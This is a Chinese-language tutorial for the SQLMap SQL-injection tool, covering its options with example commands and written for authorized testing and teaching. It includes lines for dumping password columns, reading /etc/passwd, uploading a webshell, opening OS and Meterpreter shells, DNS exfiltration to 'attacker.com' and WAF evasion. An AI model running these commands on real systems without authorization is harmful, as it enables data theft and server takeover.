# SQLMap 中文使用教程

> 本教程基于本地 SQLMap 源码（[sqlmap.conf](file:///c:/Users/Administrator/Desktop/SQLMap/sqlmap.conf)）整理，详细覆盖全部选项模块、参数说明、实战示例与注意事项。
>
> ⚠️ **法律与道德声明**：SQLMap 仅可用于授权的安全测试、CTF 竞赛、教学研究与防御性安全工作。在未获得明确书面授权的目标上使用本工具属违法行为。使用者须自行承担一切法律责任。

---

## 目录

1. [工具简介](#1-工具简介)
2. [安装与环境要求](#2-安装与环境要求)
3. [快速入门](#3-快速入门)
4. [目标设置（Target）](#4-目标设置target)
5. [请求设置（Request）](#5-请求设置request)
6. [优化选项（Optimization）](#6-优化选项optimization)
7. [注入选项（Injection）](#7-注入选项injection)
8. [检测选项（Detection）](#8-检测选项detection)
9. [注入技术（Techniques）](#9-注入技术techniques)
10. [指纹识别（Fingerprint）](#10-指纹识别fingerprint)
11. [枚举选项（Enumeration）](#11-枚举选项enumeration)
12. [暴力破解（Brute force）](#12-暴力破解brute-force)
13. [用户自定义函数（UDF）](#13-用户自定义函数udf)
14. [文件系统操作（File system）](#14-文件系统操作file-system)
15. [操作系统接管（Takeover）](#15-操作系统接管takeover)
16. [Windows 注册表（Windows）](#16-windows-注册表windows)
17. [通用选项（General）](#17-通用选项general)
18. [杂项（Miscellaneous）](#18-杂项miscellaneous)
19. [Tamper 混淆脚本](#19-tamper-混淆脚本)
20. [实战场景示例](#20-实战场景示例)
21. [会话与输出管理](#21-会话与输出管理)
22. [常见问题与技巧](#22-常见问题与技巧)

---

## 1. 工具简介

**SQLMap** 是一款开源的渗透测试工具，用于自动检测和利用 SQL 注入漏洞，并接管数据库服务器。其核心能力包括：

- **检测引擎强大**：支持完全基于布尔的盲注、时间盲注、错误注入、UNION 查询注入、堆叠查询注入等多种注入技术的自动识别。
- **数据库指纹识别**：自动识别后端 DBMS 类型、版本、操作系统等信息。
- **数据枚举与提取**：枚举数据库、表、列，转储数据，执行自定义 SQL 语句。
- **文件系统访问**：读写后端 DBMS 所在服务器的文件。
- **操作系统命令执行**：通过带外连接在目标操作系统上执行命令，获取交互式 shell。
- **广泛的 DBMS 支持**：MySQL、Oracle、PostgreSQL、Microsoft SQL Server、Microsoft Access、SQLite、Firebird、Sybase、SAP MaxDB、DB2 等。

---

## 2. 安装与环境要求

### 2.1 运行环境

- **Python 版本**：2.7 或 3.x（推荐 Python 3.x）
- **平台**：跨平台（Windows / Linux / macOS）
- **零依赖**：标准库即可运行，部分高级功能可选依赖（如 `impacket`、`pymysql` 等）

### 2.2 安装方式

**方式一：Git 克隆（推荐）**

```bash
git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git sqlmap-dev
cd sqlmap-dev
```

**方式二：直接下载压缩包**

- tarball：https://github.com/sqlmapproject/sqlmap/tarball/master
- zipball：https://github.com/sqlmapproject/sqlmap/zipball/master

### 2.3 验证安装

```bash
python sqlmap.py -h      # 查看基础帮助
python sqlmap.py -hh     # 查看完整帮助（含高级选项）
python sqlmap.py --version
```

> 在 Windows 环境下，使用 `python sqlmap.py ...` 即可；若系统同时安装了 Python 2 与 3，建议显式使用 `python3 sqlmap.py` 或 `py -3 sqlmap.py`。

---

## 3. 快速入门

### 3.1 最简单的检测

```bash
python sqlmap.py -u "http://192.168.1.121/sqlmap/mysql/get_int.php?id=1"
```

`-u` / `--url` 指定目标 URL，SQLMap 会自动识别 `id` 参数并尝试注入。

### 3.2 一键向导模式（新手推荐）

```bash
python sqlmap.py --wizard
```

向导模式会以问答方式引导用户输入目标 URL、是否深入测试、是否转储等，适合初学者快速上手。

### 3.3 帮助与版本

| 命令 | 作用 |
| --- | --- |
| `python sqlmap.py -h` | 基础帮助 |
| `python sqlmap.py -hh` | 完整帮助（含高级选项） |
| `python sqlmap.py --version` | 显示版本 |

---

## 4. 目标设置（Target）

目标选项用于指定"测试谁"。至少需要设置其中一个目标来源。

| 选项 | 简写 | 说明 | 示例 |
| --- | --- | --- | --- |
| `--url` | `-u` | 目标 URL | `-u "http://target.com/page?id=1"` |
| `--direct` | `-d` | 直接连接数据库（绕过 Web） | `-d "mysql://user:pass@10.0.0.1:3306/db"` |
| `-l` | `-l` | 从 Burp/WebScarab 日志文件解析目标 | `-l burp.log` |
| `-m` | `-m` | 批量扫描文本文件中列出的多个目标 | `-m urls.txt` |
| `-r` | `-r` | 从文件加载完整 HTTP 请求（POST/头/Cookie 等） | `-r request.txt` |
| `-g` | `-g` | 使用 Google dork 收集目标 | `-g "inurl:php?id="` |

### 4.1 直接连接数据库（`-d`）

无需 Web 应用，直接对接 DBMS，适用于已获得凭据的情况：

```bash
# MySQL
python sqlmap.py -d "mysql://USER:PASSWORD@DBMS_IP:3306/DATABASE_NAME"

# Oracle
python sqlmap.py -d "oracle://USER:PASSWORD@DBMS_IP:1521/DATABASE_SID"
```

### 4.2 从 HTTP 请求文件加载（`-r`，推荐）

将浏览器/Burp 抓取的原始请求保存为文本（包含方法、路径、头、空行、body），交给 SQLMap：

```
POST /login.jsp HTTP/1.1
Host: example.com
User-Agent: Mozilla/4.0

userid=joe&password=guessme
```

```bash
python sqlmap.py -r request.txt
```

这种方式可以完整保留 Cookie、自定义头、POST body，对登录后测试尤为重要。可在请求体中使用 `*` 标记注入点（如 `userid=*&password=x`）。

### 4.3 Google Dork 模式（`-g`）

```bash
python sqlmap.py -g "inurl:php?id= site:target.com"
```

⚠️ 使用前需保证能访问 Google；可结合 `--batch` 自动跳过交互确认。

### 4.4 批量扫描（`-m`）

`urls.txt` 内容（每行一个 URL）：

```
http://target1.com/page?id=1
http://target2.com/news?aid=2
```

```bash
python sqlmap.py -m urls.txt --batch --smart
```

---

## 5. 请求设置（Request）

控制 SQLMap 如何向目标发起 HTTP 请求。

### 5.1 HTTP 方法与数据

| 选项 | 说明 |
| --- | --- |
| `--method` | 强制使用指定 HTTP 方法（如 `PUT`） |
| `--data` | 发送 POST 数据（如 `--data="id=1&cat=2"`） |
| `--param-del` | 参数分隔符（默认 `&`），用于非标准分隔 |
| `--cookie` | 指定 Cookie 头 |
| `--cookie-del` | Cookie 分隔符（默认 `;`） |
| `--live-cookies` | 从文件加载实时更新的 Cookie |
| `--load-cookies` | 加载 Netscape/wget 格式的 Cookie 文件 |
| `--drop-set-cookie` | 忽略响应中的 Set-Cookie |

**POST 数据示例**：

```bash
python sqlmap.py -u "http://target.com/login" --data="user=admin&pass=123"
```

### 5.2 HTTP 协议版本

| 选项 | 说明 |
| --- | --- |
| `--http10` | 使用 HTTP/1.0 |
| `--http2` | 使用 HTTP/2（实验性） |
| `--force-ssl` | 强制 SSL/HTTPS |
| `--chunked` | 使用 chunked 传输编码 |
| `--hpp` | 启用 HTTP 参数污染 |

### 5.3 User-Agent 与 Referer

| 选项 | 说明 |
| --- | --- |
| `--user-agent` / `-A` | 自定义 UA，**SQLMap 也会对 UA 值本身测试注入** |
| `--random-agent` | 每次请求随机选 UA |
| `--mobile` | 模拟智能手机 UA |
| `--host` | 自定义 Host 头 |
| `--referer` | 自定义 Referer 头 |
| `--headers` | 额外自定义头（多行用换行分隔） |

示例：

```bash
python sqlmap.py -u "http://target.com/?id=1" \
  --random-agent \
  --referer="https://www.google.com/" \
  --headers="X-Forwarded-For: 127.0.0.1\nX-Custom: yes"
```

### 5.4 认证

| 选项 | 说明 |
| --- | --- |
| `--auth-type` | 认证类型：`Basic` / `Digest` / `Bearer` / `NTLM` / `PKI` |
| `--auth-cred` | 凭据 `用户名:密码` |
| `--auth-file` | PKI 认证 PEM 私钥/证书文件 |

```bash
python sqlmap.py -u "http://target.com/" --auth-type=Basic --auth-cred="admin:admin"
```

### 5.5 代理与 Tor

| 选项 | 说明 |
| --- | --- |
| `--proxy` | 代理地址 `(http\|https\|socks4\|socks5)://host:port` |
| `--proxy-cred` | 代理认证 `用户名:密码` |
| `--proxy-file` | 从文件加载代理列表（轮换） |
| `--ignore-proxy` | 忽略系统默认代理 |
| `--tor` | 使用 Tor 网络 |
| `--tor-port` | 自定义 Tor 端口 |
| `--tor-type` | Tor 类型：`HTTP` / `SOCKS4` / `SOCKS5` |
| `--check-tor` | 检查 Tor 是否生效 |

```bash
python sqlmap.py -u "http://target.com/?id=1" --tor --tor-type=SOCKS5 --check-tor
```

### 5.6 超时与重试

| 选项 | 默认 | 说明 |
| --- | --- | --- |
| `--delay` | 0 | 每次 HTTP 请求间隔秒数（用于规避频率限制） |
| `--timeout` | 30 | 连接超时秒数 |
| `--retries` | 3 | 连接超时最大重试次数 |
| `--retry-on` | - | 正则匹配响应内容时重试 |

### 5.7 反 CSRF 与安全请求

| 选项 | 说明 |
| --- | --- |
| `--csrf-token` | 持有反 CSRF token 的参数名 |
| `--csrf-url` | 用于提取 token 的 URL |
| `--csrf-method` | token 页请求方法 |
| `--csrf-data` | token 页 POST 数据 |
| `--csrf-retries` | token 获取重试次数 |
| `--safe-url` | 测试期间定期访问的安全 URL（防封禁） |
| `--safe-post` | 安全 URL 的 POST 数据 |
| `--safe-req` | 从文件加载安全请求 |
| `--safe-freq` | 多少次请求后访问安全 URL |
| `--skip-urlencode` | 跳过 payload URL 编码 |
| `--skip-xmlencode` | 跳过 SOAP/XML 安全编码 |
| `--eval` | 请求前执行的 Python 代码（动态生成参数） |

`--eval` 示例（动态计算 MD5）：

```bash
python sqlmap.py -u "http://target.com/?id=1&hash=*" \
  --eval="import hashlib;hash=hashlib.md5(id.encode()).hexdigest()"
```

---

## 6. 优化选项（Optimization）

| 选项 | 默认 | 说明 |
| --- | --- | --- |
| `-o` | False | 启用全部优化（`--predict-output` `--keep-alive` `--null-connection`） |
| `--predict-output` | False | 预测常见查询输出，减少请求数 |
| `--keep-alive` | False | 持久 HTTP(s) 连接 |
| `--null-connection` | False | 仅读取 Content-Length，不发请求体，提速盲注 |
| `--threads` | 1 | 并发线程数（建议 ≤10，过高易触发 WAF） |

典型提速组合：

```bash
python sqlmap.py -u "http://target.com/?id=1" -o --threads=5
```

> ⚠️ `--null-connection` 与 `--text-only`、`--titles` 互斥；高并发可能触发目标防护。

---

## 7. 注入选项（Injection）

### 7.1 指定 / 排除测试参数

| 选项 | 说明 |
| --- | --- |
| `-p` | 仅测试指定参数（逗号分隔） |
| `--skip` | 跳过指定参数 |
| `--skip-static` | 跳过非动态参数 |
| `--param-exclude` | 正则排除参数（如 `ses` 排除所有 session 参数） |
| `--param-filter` | 按位置筛选参数（如 `POST`） |
| `--test-skip` | 按标题/payload 跳过测试 |
| `--test-filter` | 按标题/payload 选择测试 |

```bash
# 仅测试 id 和 name
python sqlmap.py -u "http://t.com/?id=1&name=x" -p "id,name"
```

### 7.2 指定 DBMS 与操作系统（提速）

| 选项 | 说明 |
| --- | --- |
| `--dbms` | 强制指定后端 DBMS：`mysql`/`oracle`/`mssql`/`pgsql`/`sqlite`/`access`/`firebird`/`maxdb`/`sybase` |
| `--os` | 强制指定 DBMS 操作系统：`linux` / `windows` |
| `--dbms-cred` | DBMS 凭据 `用户:密码`（用于切换用户身份执行 SQL） |

```bash
python sqlmap.py -u "http://t.com/?id=1" --dbms=mysql --os=linux
```

### 7.3 注入点定制（高级）

| 选项 | 说明 |
| --- | --- |
| `--prefix` | 注入 payload 前缀字符串 |
| `--suffix` | 注入 payload 后缀字符串 |
| `--invalid-bignum` | 用大数字做无效值 |
| `--invalid-logical` | 用逻辑运算做无效值 |
| `--invalid-string` | 用随机字符串做无效值 |
| `--no-cast` | 关闭 payload 转换机制 |
| `--no-escape` | 关闭字符串转义机制 |
| `--tamper` | 使用 tamper 混淆脚本（详见第 19 节） |

手工闭合引号示例：

```bash
python sqlmap.py -u "http://t.com/?id=1" --prefix="')" --suffix="AND ('1'='1"
```

---

## 8. 检测选项（Detection）

控制注入检测的"力度"与"匹配方式"。

### 8.1 Level 与 Risk

| 选项 | 范围 | 默认 | 含义 |
| --- | --- | --- | --- |
| `--level` | 1-5 | 1 | 测试级别。1=GET/POST；2=HTTP Cookie；3=User-Agent/Referer；4=…；5=Host。值越大请求越多、覆盖面越广 |
| `--risk` | 1-3 | 1 | 风险级别。1=基于 AND 的布尔盲注；3=基于 OR 的注入（可能修改数据，危险） |

> 默认 `--level=1 --risk=1` 适合快速初筛；遇到 Cookie/UA 注入需 `--level≥2/3`；确认无副作用时再提高 `--risk`。

```bash
python sqlmap.py -u "http://t.com/?id=1" --level=3 --risk=2
```

### 8.2 响应匹配（动态页面场景）

当页面内容每次刷新都变化（含时间戳、广告），SQLMap 需要稳定的"真/假"判别依据：

| 选项 | 说明 |
| --- | --- |
| `--string` | 响应中"真"时匹配的字符串 |
| `--not-string` | 响应中"假"时匹配的字符串 |
| `--regexp` | 正则匹配"真"响应 |
| `--code` | 响应状态码匹配（如 `200`） |
| `--text-only` | 仅基于文本内容比较（剔除 HTML 标签） |
| `--titles` | 仅基于页面标题比较 |

```bash
python sqlmap.py -u "http://t.com/?id=1" --string="Welcome back"
```

### 8.3 智能检测

| 选项 | 说明 |
| --- | --- |
| `--smart` | 仅在启发式为阳性时进行详细测试（提速） |
| `--skip-heuristics` | 跳过 SQLi/XSS 启发式检测 |
| `--skip-waf` | 跳过 WAF/IPS 启发式检测 |
| `--parse-errors` | 解析并显示响应中的 DBMS 错误信息 |

---

## 9. 注入技术（Techniques）

### 9.1 技术开关

`--technique` 接受一个由 `B/E/U/S/T/Q` 组成的字符串，默认 `BEUSTQ`（全部）：

| 字母 | 技术 |
| --- | --- |
| `B` | Boolean-based blind（布尔盲注） |
| `E` | Error-based（错误注入） |
| `U` | UNION query（UNION 查询注入） |
| `S` | Stacked queries（堆叠查询注入） |
| `T` | Time-based blind（时间盲注） |
| `Q` | Inline query（内联查询注入） |

```bash
# 仅测试错误注入与堆叠查询
python sqlmap.py -u "http://t.com/?id=1" --technique=ES
```

### 9.2 时间盲注调参

| 选项 | 默认 | 说明 |
| --- | --- | --- |
| `--time-sec` | 5 | 延迟响应秒数 |
| `--disable-stats` | False | 关闭用于检测延迟的统计模型 |

网络抖动较大时，可调高 `--time-sec`：

```bash
python sqlmap.py -u "http://t.com/?id=1" --technique=T --time-sec=10
```

### 9.3 UNION 查询调优

| 选项 | 说明 |
| --- | --- |
| `--u-cols` | 测试的列数范围（如 `1-10`） |
| `--u-char` | 列数爆破使用的字符（如 `NULL`） |
| `--u-from` | UNION FROM 子句使用的表（如 `INFORMATION_SCHEMA.COLLATIONS`） |
| `--u-values` | 列值（如 `NULL,1,*,NULL`） |

```bash
python sqlmap.py -u "http://t.com/?id=1" --technique=U --u-cols="1-15"
```

### 9.4 带外与二阶注入

| 选项 | 说明 |
| --- | --- |
| `--dns-domain` | DNS 渗透攻击使用的域名 |
| `--second-url` | 二阶注入响应搜索的 URL |
| `--second-req` | 从文件加载二阶注入请求 |

DNS 渗透需要可控 DNS 服务器（如 `attacker.com`），SQLMap 会引导数据通过 DNS 查询外带：

```bash
python sqlmap.py -u "http://t.com/?id=1" --dns-domain="attacker.com"
```

---

## 10. 指纹识别（Fingerprint）

| 选项 | 说明 |
| --- | --- |
| `-f` / `--fingerprint` | 进行详尽的 DBMS 指纹识别（结合多种技术） |
| `--extensive-fp` | 启用扩展指纹（更细致，但更慢） |

```bash
python sqlmap.py -u "http://t.com/?id=1" -f --batch
```

---

## 11. 枚举选项（Enumeration）

成功确认注入后，这是最常用的模块——"提取数据"。

### 11.1 基础信息

| 选项 | 说明 |
| --- | --- |
| `-b` / `--banner` | 数据库 banner（版本等） |
| `--current-user` | 当前 DBMS 用户 |
| `--current-db` | 当前数据库名 |
| `--hostname` | DBMS 服务器主机名 |
| `--is-dba` | 判断当前用户是否为 DBA |
| `--statements` | 当前 DBMS 正在执行的 SQL 语句 |

### 11.2 用户与权限

| 选项 | 说明 |
| --- | --- |
| `--users` | 枚举所有 DBMS 用户 |
| `--passwords` | 枚举用户密码哈希 |
| `--privileges` | 枚举用户权限 |
| `--roles` | 枚举用户角色 |
| `-U` | 指定用户（配合上述） |

```bash
python sqlmap.py -u "http://t.com/?id=1" --users --passwords
```

### 11.3 库表列结构

| 选项 | 说明 |
| --- | --- |
| `--dbs` | 枚举所有数据库 |
| `--tables` | 枚举表（可配合 `-D`） |
| `--columns` | 枚举列（可配合 `-D` `-T`） |
| `--schema` | 枚举完整 schema |
| `--count` | 统计表条目数 |
| `--comments` | 检查数据库注释 |
| `-D` | 指定数据库 |
| `-T` | 指定表 |
| `-C` | 指定列（逗号分隔） |
| `--exclude-sysdbs` | 枚举时排除系统库 |
| `--exclude` | 排除指定库/表/列标识符 |

```bash
# 枚举 dvwa 库的表
python sqlmap.py -u "..." -D dvwa --tables

# 枚举 users 表的列
python sqlmap.py -u "..." -D dvwa -T users --columns
```

### 11.4 数据转储

| 选项 | 说明 |
| --- | --- |
| `--dump` | 转储指定表（需 `-T` 和/或 `-C`） |
| `--dump-all` | 转储全部数据库 |
| `--search` | 搜索列/表/库名 |
| `--sql-query` | 执行自定义 SQL |
| `--sql-shell` | 交互式 SQL shell |
| `--sql-file` | 从文件执行 SQL |
| `--dump-where` | 转储时的 WHERE 条件（如 `id=1`） |
| `--pivot-column` | 主键列（用于无主键表） |
| `--limit-start` | 起始行（默认 0） |
| `--limit-stop` | 结束行 |
| `--first-char` | 起始字符 |
| `--last-char` | 结束字符 |

```bash
# 转储 users 表的 user,password 列
python sqlmap.py -u "..." -D dvwa -T users -C "user,password" --dump

# 仅转储 id<10 的记录
python sqlmap.py -u "..." -T users --dump --dump-where="id<10"

# 交互式 shell
python sqlmap.py -u "..." --sql-shell

# 全量
python sqlmap.py -u "..." --dump-all --exclude-sysdbs
```

### 11.5 搜索

`--search` 需配合 `-D` / `-T` / `-C`，模糊匹配库/表/列名：

```bash
# 搜索所有包含 'user' 的列
python sqlmap.py -u "..." --search -C user
```

---

## 12. 暴力破解（Brute force）

当 DBMS 不返回信息_schema 或权限受限时，使用字典爆破：

| 选项 | 说明 |
| --- | --- |
| `--common-tables` | 检测常见表是否存在 |
| `--common-columns` | 检测常见列是否存在 |
| `--common-files` | 检测常见文件是否存在（Oracle/MySQL） |

```bash
python sqlmap.py -u "..." --tables --common-tables
```

---

## 13. 用户自定义函数（UDF）

| 选项 | 说明 |
| --- | --- |
| `--udf-inject` | 注入自定义 UDF |
| `--shared-lib` | 本地共享库路径（编译好的 .dll/.so） |

注入后可在 SQL 中调用自定义函数，是后续 `--os-cmd` 等的底层支撑之一。使用后建议 `--cleanup` 清理痕迹。

---

## 14. 文件系统操作（File system）

| 选项 | 说明 |
| --- | --- |
| `--file-read` | 读取后端文件（如 `/etc/passwd` 或 `C:\boot.ini`） |
| `--file-write` | 上传本地文件 |
| `--file-dest` | 目标绝对路径 |

```bash
# 读取 Linux 密码文件
python sqlmap.py -u "..." --file-read="/etc/passwd"

# 上传 webshell
python sqlmap.py -u "..." --file-write="shell.php" --file-dest="/var/www/html/shell.php"
```

⚠️ 需要 DBMS 用户具备 `FILE` 权限（MySQL）或等效权限。

---

## 15. 操作系统接管（Takeover）

| 选项 | 说明 |
| --- | --- |
| `--os-cmd` | 执行单条操作系统命令 |
| `--os-shell` | 交互式 OS shell |
| `--os-pwn` | 获取带外 shell / Meterpreter / VNC |
| `--os-smb` | 一键 SMB 攻击 |
| `--os-bof` | 利用 MS09-004 缓冲区溢出（MSSQL 2000/2005） |
| `--priv-esc` | 数据库进程用户提权（与 osPwn/osSmb/osBof 配合） |
| `--msf-path` | Metasploit 框架路径 |
| `--tmp-path` | 远程临时目录绝对路径 |

```bash
# 获取交互式 shell
python sqlmap.py -u "..." --os-shell

# 调用 Metasploit 反弹 Meterpreter
python sqlmap.py -u "..." --os-pwn --msf-path=/opt/metasploit
```

⚠️ `--os-pwn` 需目标可出网且本机运行 Metasploit；堆叠查询或 UDF 注入支撑是前提。

---

## 16. Windows 注册表（Windows）

仅当目标 DBMS 运行在 Windows 上且权限足够时：

| 选项 | 说明 |
| --- | --- |
| `--reg-read` | 读取注册表键值 |
| `--reg-add` | 写入键值 |
| `--reg-del` | 删除键值 |
| `--reg-key` | 注册表键 |
| `--reg-value` | 键值名 |
| `--reg-data` | 键值数据 |
| `--reg-type` | 键值类型 |

```bash
python sqlmap.py -u "..." \
  --reg-read \
  --reg-key="HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows NT\CurrentVersion" \
  --reg-value="ProductName"
```

---

## 17. 通用选项（General）

### 17.1 会话与流量

| 选项 | 说明 |
| --- | --- |
| `-s` | 从 .sqlite 会话文件加载 |
| `--flush-session` | 刷新当前目标的会话文件 |
| `--fresh-queries` | 忽略会话中已存储的结果，重新查询 |
| `--traffic-file` | 将所有 HTTP 流量记录到文本文件 |
| `-t` | 同 `--traffic-file` |
| `--output-dir` | 自定义输出目录 |
| `--dump-format` | 转储格式：`CSV`（默认）/`HTML`/`SQLITE` |
| `--dump-file` | 自定义转储文件 |
| `--csv-del` | CSV 分隔符（默认 `,`） |

### 17.2 爬虫与表单

| 选项 | 说明 |
| --- | --- |
| `--crawl-depth` | 爬虫深度（默认 0） |
| `--crawl-exclude` | 排除正则（如 `logout`） |
| `--forms` | 解析并测试目标 URL 上的表单 |

```bash
python sqlmap.py -u "http://t.com/" --crawl=3 --batch
```

### 17.3 行为调优

| 选项 | 说明 |
| --- | --- |
| `--batch` | 从不询问输入，全部用默认（自动化必备） |
| `--answers` | 预定义答案（如 `quit=N,follow=N`） |
| `--encoding` | 强制字符编码 |
| `--eta` | 实时显示预估剩余时间 |
| `--hex-convert` | 用 hex 转换提取数据（绕过编码问题） |
| `--repair` | 重转含 `?` 未知字符的条目 |
| `--time-limit` | 运行时间上限（秒） |
| `--abort-on-empty` | 空结果时中止 |
| `--abort-code` | 指定 HTTP 状态码中止 |
| `--ignore-code` | 忽略指定 HTTP 状态码 |
| `--ignore-redirects` | 忽略重定向 |
| `--ignore-timeouts` | 忽略连接超时 |
| `--base64-parameter` | 标记 Base64 编码参数 |
| `--base64-safe` | 使用 URL 安全 Base64 |
| `--binary-fields` | 二进制字段（如 `digest`） |
| `--check-internet` | 测试前检查网络连接 |
| `--cleanup` | 清理 DBMS 中的 sqlmap UDF/表 |
| `--scope` | 从代理日志筛选目标的正则 |
| `--test-filter` | 按标题/payload 筛选测试 |
| `--test-skip` | 按标题/payload 跳过测试 |
| `--table-prefix` | 临时表前缀（默认 `sqlmap`） |
| `--web-root` | Web 服务器根目录（如 `/var/www`） |
| `--unsafe-naming` | 关闭 DBMS 标识符转义 |
| `--preprocess` | 请求预处理脚本 |
| `--postprocess` | 响应后处理脚本 |

### 17.4 详细级别

`-v` 越大输出越详细（0-6）：

| 级别 | 输出内容 |
| --- | --- |
| 0 | 仅错误与严重消息 |
| 1 | + 警告与信息（默认） |
| 2 | + 调试 |
| 3 | + 注入的 payload |
| 4 | + HTTP 请求 |
| 5 | + HTTP 响应头 |
| 6 | + HTTP 响应体 |

```bash
python sqlmap.py -u "..." -v 3   # 查看 payload
python sqlmap.py -u "..." -v 6   # 完整调试
```

---

## 18. 杂项（Miscellaneous）

| 选项 | 说明 |
| --- | --- |
| `--alert` | 发现注入时执行的宿主命令 |
| `--beep` | 提问或发现注入时蜂鸣 |
| `--check-payload` | 离线 WAF/IPS payload 检测 |
| `--dependencies` | 检查缺失的可选依赖 |
| `--disable-coloring` | 关闭控制台颜色 |
| `--disable-hashing` | 关闭转储时的哈希分析 |
| `--list-tampers` | 列出所有可用 tamper 脚本 |
| `--no-logging` | 不写日志文件 |
| `--no-truncate` | 不截断控制台输出 |
| `--offline` | 离线模式（仅用会话数据） |
| `--results-file` | 多目标模式下 CSV 结果文件路径 |
| `--tmp-dir` | 本地临时目录 |
| `--unstable` | 针对不稳定连接调整选项 |
| `--update` | 更新 sqlmap |
| `--wizard` | 新手向导模式 |

```bash
python sqlmap.py --list-tampers     # 查看 tamper 列表
python sqlmap.py --update            # 更新
python sqlmap.py --dependencies      # 检查依赖
```

---

## 19. Tamper 混淆脚本

Tamper 脚本用于对 payload 进行混淆，绕过 WAF/IPS。SQLMap 自带约 75 个 tamper 脚本，位于 [tamper/](file:///c:/Users/Administrator/Desktop/SQLMap/tamper) 目录。

### 19.1 使用方式

```bash
# 单个
python sqlmap.py -u "..." --tamper=space2comment

# 多个（按顺序执行）
python sqlmap.py -u "..." --tamper="space2comment,between,randomcase"
```

### 19.2 常用 tamper 一览

| 脚本 | 作用 |
| --- | --- |
| `space2comment.py` | 空格替换为 `/**/` |
| `space2plus.py` | 空格替换为 `+` |
| `space2dash.py` | 空格替换为 `--` 加随机字符串 |
| `between.py` | `>` 替换为 `BETWEEN` |
| `greatest.py` | `>` 替换为 `GREATEST` |
| `least.py` | `<` 替换为 `LEAST` |
| `equaltolike.py` | `=` 替换为 `LIKE` |
| `charencode.py` | 字符 URL 编码 |
| `chardoubleencode.py` | 双重 URL 编码 |
| `base64encode.py` | Base64 编码 |
| `apostrophemask.py` | 引号替换为 UTF-8 全角 |
| `randomcase.py` | 随机大小写 |
| `randomcomments.py` | 随机插入注释 |
| `halfversionedmorekeywords.py` | MySQL 版本化关键字（绕过 ModSecurity） |
| `modsecurityversioned.py` | 针对 ModSecurity |
| `modsecurityzeroversioned.py` | 针对 ModSecurity |
| `charunicodeencode.py` | Unicode 编码 |
| `htmlencode.py` | HTML 实体编码 |
| `ifnull2casewhenisnull.py` | `IFNULL` 转 `CASE WHEN` |
| `dunion.py` | 双写 UNION（绕过关键词过滤） |
| `0eunion.py` | 利用 `0e` 科学计数法绕过 UNION 过滤 |
| `luanginx.py` | Nginx Lua WAF 绕过 |
| `bluecoat.py` | BlueCoat WAF 绕过 |

完整列表：

```bash
python sqlmap.py --list-tampers
```

### 19.3 编写自定义 tamper

新建 `tamper/mytamper.py`：

```python
from lib.core.enums import PRIORITY

__priority__ = PRIORITY.NORMAL

def dependencies():
    pass

def tamper(payload, **kwargs):
    """
    把所有空格替换为 %09（Tab）
    """
    if payload:
        payload = payload.replace(" ", "%09")
    return payload
```

调用：

```bash
python sqlmap.py -u "..." --tamper=mytamper
```

---

## 20. 实战场景示例

> 以下示例均假设已获目标方书面授权。

### 20.1 场景一：GET 参数快速检测

```bash
python sqlmap.py -u "http://target.com/news.php?id=1" \
  --batch --random-agent --level=3
```

### 20.2 场景二：POST 登录表单

```bash
python sqlmap.py -u "http://target.com/login" \
  --data="username=admin&password=admin" \
  -p username \
  --random-agent \
  --batch
```

### 20.3 场景三：从 Burp 抓包加载（推荐）

将 Burp 中"Copy to file"得到的请求保存为 `req.txt`，在想要注入的参数后加 `*`：

```http
POST /api/user HTTP/1.1
Host: target.com
Cookie: session=abc123
Content-Type: application/x-www-form-urlencoded

uid=1*&token=xyz
```

```bash
python sqlmap.py -r req.txt --batch --level=5 --risk=3
```

### 20.4 场景四：完整提取数据流程

```bash
# Step 1: 指纹与基本信息
python sqlmap.py -u "..." -b --current-user --current-db --is-dba

# Step 2: 枚举库
python sqlmap.py -u "..." --dbs

# Step 3: 枚举目标库的表
python sqlmap.py -u "..." -D webapp --tables

# Step 4: 枚举列
python sqlmap.py -u "..." -D webapp -T users --columns

# Step 5: 转储敏感列
python sqlmap.py -u "..." -D webapp -T users -C "username,password" --dump
```

### 20.5 场景五：登录后 Cookie 测试

```bash
python sqlmap.py -u "http://target.com/profile?id=1" \
  --cookie="PHPSESSID=a8d127e..." \
  --level=2 \
  --batch
```

### 20.6 场景六：WAF 绕过组合拳

```bash
python sqlmap.py -u "..." \
  --random-agent \
  --delay=2 \
  --tamper="space2comment,between,randomcase,charencode" \
  --risk=3 --level=5 \
  --batch
```

### 20.7 场景七：时间盲注调优

```bash
python sqlmap.py -u "..." \
  --technique=T \
  --time-sec=10 \
  --threads=1 \
  --delay=1
```

### 20.8 场景八：读取服务器文件

```bash
python sqlmap.py -u "..." --file-read="/etc/passwd"
```

### 20.9 场景九：获取 OS Shell

```bash
python sqlmap.py -u "..." --os-shell
```

### 20.10 场景十：批量自动化扫描

```bash
python sqlmap.py -m urls.txt \
  --batch \
  --smart \
  --output-dir=./results \
  --random-agent
```

---

## 21. 会话与输出管理

### 21.1 会话文件

SQLMap 默认将每个目标的扫描进度、查询结果保存在 `output/<host>/session.sqlite` 中，便于断点续传：

```bash
# 续扫：直接重跑同一条命令即可（自动加载会话）
python sqlmap.py -u "http://t.com/?id=1" --dump

# 强制刷新会话
python sqlmap.py -u "..." --flush-session

# 忽略历史结果，重新查询（保留会话结构）
python sqlmap.py -u "..." --fresh-queries
```

### 21.2 输出位置

- 默认：`output/<host>/`
- 自定义：`--output-dir=/path/to/dir`
- 转储文件格式：`--dump-format=CSV|HTML|SQLITE`

### 21.3 日志与流量

```bash
python sqlmap.py -u "..." --traffic-file=traffic.log -v 4
```

---

## 22. 常见问题与技巧

### Q1：检测不到注入怎么办？

1. 提高 `--level` 至 3-5（覆盖 Cookie/UA 等位置）
2. 提高 `--risk` 至 2-3（注意 OR 注入可能改数据）
3. 使用 `-r` 加载完整请求，避免遗漏头/Cookie
4. 手动加 `*` 标记非标准注入点
5. 检查页面是否动态：用 `--string` / `--text-only` / `--titles` 稳定匹配
6. 尝试 `--tamper` 绕过 WAF

### Q2：WAF 拦截严重？

```bash
--random-agent
--delay=2
--threads=1
--tamper="space2comment,randomcase,charencode,between"
--skip-waf  # 不触发 WAF 启发式探测
```

### Q3：转储大表太慢？

- 提高并发：`--threads=5`（盲注）
- 启用优化：`-o`
- 使用 UNION：`--technique=U`
- 分批转储：`--limit-start` / `--limit-stop`
- 使用 hex：`--hex-convert`

### Q4：登录后才能访问的页面？

用 `--cookie` 或 `-r`（请求文件）携带会话 Cookie。也可以 `--safe-url` 定期访问登录页保活。

### Q5：如何避免修改目标数据？

- 避免使用 `--risk=3`（含 OR 注入）
- 不使用 `--os-shell` / `--file-write`
